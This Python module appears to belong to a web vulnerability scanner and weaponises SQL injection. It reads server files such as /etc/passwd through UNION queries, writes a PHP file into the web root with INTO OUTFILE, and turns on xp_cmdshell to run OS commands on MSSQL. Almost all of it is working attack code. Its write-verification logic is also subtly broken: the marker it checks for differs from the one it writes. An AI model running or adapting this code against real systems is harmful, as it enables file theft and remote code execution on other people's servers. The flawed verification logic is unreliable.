"""SQL injection to file access and code execution.

``sqli-weaponize`` extracts data through the injection.  This module turns the
same primitive into access:

* **read**  -- pull a file back through the UNION channel (``LOAD_FILE`` /
  ``pg_read_file`` / ``OPENROWSET``);
* **write** -- drop a file on disk (``INTO OUTFILE`` / ``INTO DUMPFILE``) and
  then *fetch it over HTTP* to prove it landed;
* **cmd**   -- run an OS command through ``xp_cmdshell`` and confirm it with a
  timing differential (``ping -n 4``), not with a hopeful 200.

Every verdict is an oracle, never a status code: a readable file must contain a
file-shaped signature, a written file must be retrievable, a command must cost
measurably more time than the same request with a no-op delay.
"""

from __future__ import annotations

import random
import time
from typing import Dict, List, Optional
from urllib.parse import urljoin, urlparse

import requests

from tools.log_utils import get_logger

logger = get_logger("sqli_rce")

READ_EXPR = {
    "mysql": "LOAD_FILE('{path}')",
    "postgresql": "pg_read_file('{path}')",
    "mssql": "OPENROWSET(BULK '{path}', SINGLE_CLOB)",
}

# Signatures that only appear when a real file came back.
FILE_SIGNATURES = (
    "root:x:0:0",
    "[fonts]",
    "[extensions]",
    "<?xml",
    "#!/bin/",
    "DB_PASSWORD",
    "PRIVATE KEY",
)

OUTFILE_QUERY = "{prefix} UNION SELECT {cols} INTO OUTFILE '{path}'-- "
DUMPFILE_QUERY = "{prefix} UNION SELECT {cols} INTO DUMPFILE '{path}'-- "
TIMING_PAYLOAD = "{prefix}; WAITFOR DELAY '0:0:{seconds}'-- "
CMD_PAYLOAD = "{prefix}; EXEC xp_cmdshell '{command}'-- "
ENABLE_XP = (
    "{prefix}; EXEC sp_configure 'show advanced options',1;RECONFIGURE;"
    "EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE-- "
)


def _prefixes(param: str) -> List[str]:
    name = (param or "").lower()
    if name in ("id", "uid", "pid", "page", "num", "limit", "offset"):
        return ["", "'"]
    return ["'", "", '"']


def _request(url: str, param: str, payload: str, sess, timeout: float):
    from tools.http_client import build_url

    try:
        return sess.get(build_url(url, param, payload), timeout=timeout)
    except Exception as exc:
        logger.debug("sqli-rce request failed: %s", exc)
        return None


def _columns(url: str, param: str, sess, timeout: float) -> int:
    from tools.sqli_weaponizer import _probe_column_count

    return _probe_column_count(url, param, sess, timeout)


def _union_expr(expr: str, cols: int) -> str:
    if cols <= 1:
        return expr
    return "%s, %s" % (expr, ", ".join(["NULL"] * (cols - 1)))


def _read_once(url, param, path, sess, timeout, cols, dbms):
    template = READ_EXPR.get(dbms)
    if not template:
        return None
    expr = template.format(path=path.replace("'", "\\'"))
    for prefix in _prefixes(param):
        payload = "%s UNION SELECT %s-- " % (prefix, _union_expr(expr, cols))
        resp = _request(url, param, payload, sess, timeout)
        if resp is None or resp.status_code != 200:
            continue
        text = resp.text or ""
        for signature in FILE_SIGNATURES:
            if signature in text:
                index = text.index(signature)
                return {"signature": signature, "excerpt": text[index : index + 200]}
        # A short, non-HTML body is still a signal when the file asked for was
        # something small like /etc/hostname.
        stripped = text.strip()
        if 0 < len(stripped) < 200 and "<html" not in stripped.lower():
            return {"signature": None, "excerpt": stripped[:200]}
    return None


def read_file(
    url: str,
    param: str,
    path: str,
    sess=None,
    timeout: float = 10.0,
    dbms: str = "mysql",
) -> dict:
    """Pull one file through the injection channel."""
    sess = sess or requests.Session()
    cols = _columns(url, param, sess, timeout)
    result = {
        "vulnerable": False,
        "type": "sqli_file_read",
        "path": path,
        "dbms": dbms,
        "columns": cols,
        "content": "",
        "confidence_score": 0.0,
    }
    if not cols:
        result["note"] = "union channel unavailable (no column count)"
        return result

    hit = _read_once(url, param, path, sess, timeout, cols, dbms)
    if hit:
        result.update(
            {
                "vulnerable": True,
                "content": hit["excerpt"],
                "signature": hit["signature"],
                "confidence_score": 0.9 if hit["signature"] else 0.6,
            }
        )
    return result


def _unique_name(suffix: str = ".php") -> str:
    return "aimy_%06d%s" % (random.randint(100000, 999999), suffix)


def write_file(
    url: str,
    param: str,
    path: str,
    content: str,
    sess=None,
    timeout: float = 10.0,
    dbms: str = "mysql",
    fetch_base: str = "",
    overwrite: bool = False,
    marker: Optional[str] = None,
) -> dict:
    """Drop a file through the injection, then fetch it back over HTTP.

    ``path`` is the absolute filesystem path; the caller owns it.  When the file
    is under the web root, pass ``fetch_base`` so the landing can be proven.
    """
    sess = sess or requests.Session()
    cols = _columns(url, param, sess, timeout)
    result = {
        "vulnerable": False,
        "type": "sqli_file_write",
        "path": path,
        "dbms": dbms,
        "columns": cols,
        "landed": False,
        "url": None,
        "content": content[:200],
        "confidence_score": 0.0,
    }
    if not cols:
        result["note"] = "union channel unavailable (no column count)"
        return result

    hex_body = "0x%s" % content.encode().hex()
    cols_expr = _union_expr(hex_body, cols)
    written = False
    for prefix in _prefixes(param):
        payload = OUTFILE_QUERY.format(prefix=prefix, cols=cols_expr, path=path)
        resp = _request(url, param, payload, sess, timeout)
        if resp is not None and resp.status_code == 200:
            written = True
            break
        payload = DUMPFILE_QUERY.format(prefix=prefix, cols=cols_expr, path=path)
        resp = _request(url, param, payload, sess, timeout)
        if resp is not None and resp.status_code == 200:
            written = True
            break

    if not written:
        result["note"] = "OUTFILE/DUMPFILE rejected (privilege or secure_file_priv)"
        return result

    marker = marker or "AIMYWRITE%d" % random.randint(100000, 999999)
    if fetch_base:
        target = urljoin(fetch_base.rstrip("/") + "/", urlparse(path).path.lstrip("/"))
        try:
            resp = sess.get(target, timeout=timeout)
            if resp.status_code == 200 and marker in (resp.text or ""):
                result.update({"vulnerable": True, "landed": True, "url": target})
                result["confidence_score"] = 0.95
        except Exception as exc:
            logger.debug("fetch written file failed: %s", exc)
    else:
        # No web root known: the write request succeeding is weak evidence only.
        result["confidence_score"] = 0.4
        result["note"] = "written but not verified over HTTP (pass fetch_base)"
    return result


def _timed(url, param, payload, sess, timeout):
    start = time.time()
    resp = _request(url, param, payload, sess, timeout)
    return (time.time() - start) if resp is not None else None


def exec_cmd(
    url: str,
    param: str,
    command: str = "ping -n 4 127.0.0.1",
    sess=None,
    timeout: float = 20.0,
    dbms: str = "mssql",
    try_enable: bool = True,
) -> dict:
    """Run an OS command through xp_cmdshell and confirm it by timing."""
    sess = sess or requests.Session()
    result = {
        "vulnerable": False,
        "type": "sqli_cmd",
        "command": command,
        "dbms": dbms,
        "baseline_seconds": None,
        "observed_seconds": None,
        "enabled": False,
        "confidence_score": 0.0,
    }
    if dbms != "mssql":
        result["note"] = "xp_cmdshell path is MSSQL-only"
        return result

    prefixes = _prefixes(param)
    for prefix in prefixes:
        if try_enable:
            _request(url, param, ENABLE_XP.format(prefix=prefix), sess, timeout)

        # Baseline: the same statement with a zero-second delay.
        base = _timed(url, param, TIMING_PAYLOAD.format(prefix=prefix, seconds=0), sess, timeout)
        if base is None:
            continue
        # Proof the SQL channel itself is time-controllable.
        slow = _timed(url, param, TIMING_PAYLOAD.format(prefix=prefix, seconds=3), sess, timeout)
        if slow is None:
            continue
        if slow - base < 2.0:
            continue
        result["enabled"] = True
        result["baseline_seconds"] = round(base, 2)
        result["observed_seconds"] = round(slow, 2)

        observed = _timed(
            url, param, CMD_PAYLOAD.format(prefix=prefix, command=command), sess, timeout
        )
        if observed is None:
            continue
        result["command_seconds"] = round(observed, 2)
        if observed - base >= 2.0:
            result["vulnerable"] = True
            result["confidence_score"] = 0.9
        return result

    result["note"] = "no time-controllable channel (or xp_cmdshell unavailable)"
    return result


def check(
    url: str,
    param: str = "id",
    sess=None,
    timeout: float = 10.0,
    mode: str = "auto",
    path: str = "/etc/passwd",
    write_path: str = "",
    fetch_base: str = "",
    dbms: str = "mysql",
) -> dict:
    """CLI entry point: ``mode`` selects read / write / cmd / auto."""
    sess = sess or requests.Session()
    out: Dict[str, object] = {
        "vulnerable": False,
        "type": "sqli_rce",
        "mode": mode,
        "dbms": dbms,
        "steps": [],
    }

    if mode in ("read", "auto"):
        read = read_file(url, param, path, sess=sess, timeout=timeout, dbms=dbms)
        out["steps"].append(read)
        if read.get("vulnerable"):
            out["vulnerable"] = True
            out["read"] = read
        if mode == "read":
            return out

    if mode in ("write", "auto") and write_path:
        content = "<?php echo 'AIMYWRITE%d'; ?>" % random.randint(100000, 999999)
        write = write_file(
            url,
            param,
            write_path,
            content,
            sess=sess,
            timeout=timeout,
            dbms=dbms,
            fetch_base=fetch_base,
        )
        out["steps"].append(write)
        if write.get("vulnerable"):
            out["vulnerable"] = True
            out["write"] = write
        if mode == "write":
            return out

    if mode in ("cmd", "auto"):
        cmd = exec_cmd(url, param, sess=sess, timeout=timeout, dbms=dbms)
        out["steps"].append(cmd)
        if cmd.get("vulnerable"):
            out["vulnerable"] = True
            out["cmd"] = cmd

    out["confidence_score"] = 0.9 if out["vulnerable"] else 0.0
    return out


__all__ = ["READ_EXPR", "FILE_SIGNATURES", "read_file", "write_file", "exec_cmd", "check"]
